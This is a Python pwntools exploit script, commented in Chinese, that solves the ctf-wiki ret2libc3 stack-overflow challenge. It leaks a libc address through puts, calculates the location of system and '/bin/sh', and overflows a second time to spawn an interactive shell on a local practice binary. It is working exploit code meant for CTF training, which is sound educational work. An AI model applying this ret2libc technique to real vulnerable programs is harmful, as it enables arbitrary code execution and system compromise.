#!/usr/bin/env python3
# ret2libc3
# 目标二进制：ctf-wiki/ctf-challenges  pwn/stackoverflow/ret2libc/ret2libc3/ret2libc3
#             （与课件地址一致：偏移 0x6c+4 = 112）
#
# 程序里既没有 system 也没有 "/bin/sh"，但可以泄露 libc：
#   第一次溢出：puts(puts@got 里的 __libc_start_main) 并返回 main 重新来一次；
#   用泄露值减去本机 libc 中 __libc_start_main 的偏移得到 libc 基址；
#   第二次溢出：system("/bin/sh")。
from pwn import *
import os
import re
import subprocess

context.arch = 'i386'
context.log_level = 'info'

os.chdir(os.path.dirname(os.path.abspath(__file__)))   # 允许从任意目录运行
elf = ELF('./ret2libc3')

puts_plt = elf.plt['puts']
libc_start_main_got = elf.got['__libc_start_main']
main = elf.symbols['main']

offset = 112

# 第一次溢出：泄露 __libc_start_main 的实际地址，然后回到 main
payload1 = flat(b'A' * offset, puts_plt, main, libc_start_main_got)

io = process('./ret2libc3')
io.recvuntil(b'Can you find it !?')
io.sendline(payload1)

leak = u32(io.recv(4))
log.info('__libc_start_main = %#x', leak)

# 找到本进程实际使用的 32 位 libc（优先问 ldd，失败再按常见路径找）
libc_path = None
try:
    out = subprocess.check_output(['ldd', './ret2libc3']).decode('utf-8', 'ignore')
    m = re.search(r'libc\.so\.6 => (\S+)', out)
    if m:
        libc_path = m.group(1)
except Exception:
    pass
if not libc_path or not os.path.exists(libc_path):
    libc_path = next(p for p in ('/lib/i386-linux-gnu/libc.so.6',
                                 '/lib32/libc.so.6',
                                 '/usr/lib32/libc.so.6') if os.path.exists(p))

libc = ELF(libc_path, checksec=False)
libc.address = leak - libc.symbols['__libc_start_main']
system = libc.symbols['system']
binsh = next(libc.search(b'/bin/sh'))
log.info('libc = %s', libc_path)
log.info('libc base = %#x, system = %#x, /bin/sh = %#x', libc.address, system, binsh)

# 第二次溢出：system("/bin/sh")
# 注意：第二次的偏移不是 112 而是 104。第一次 main 由 __libc_start_main 调用，
# 第二次是被 puts 直接 ret 回 main，入口栈指针不同，缓冲区到返回地址的距离随之变化
# （ctf-wiki 官方 exploit.py 第二次同样用 104）。
offset2 = 104

# 先吃掉第二次 main 打印的 banner，避免残留字节在 interactive 里被打成乱码
io.recvuntil(b'Can you find it !?')

io.sendline(flat(b'A' * offset2, system, 0xdeadbeef, binsh))
io.interactive()
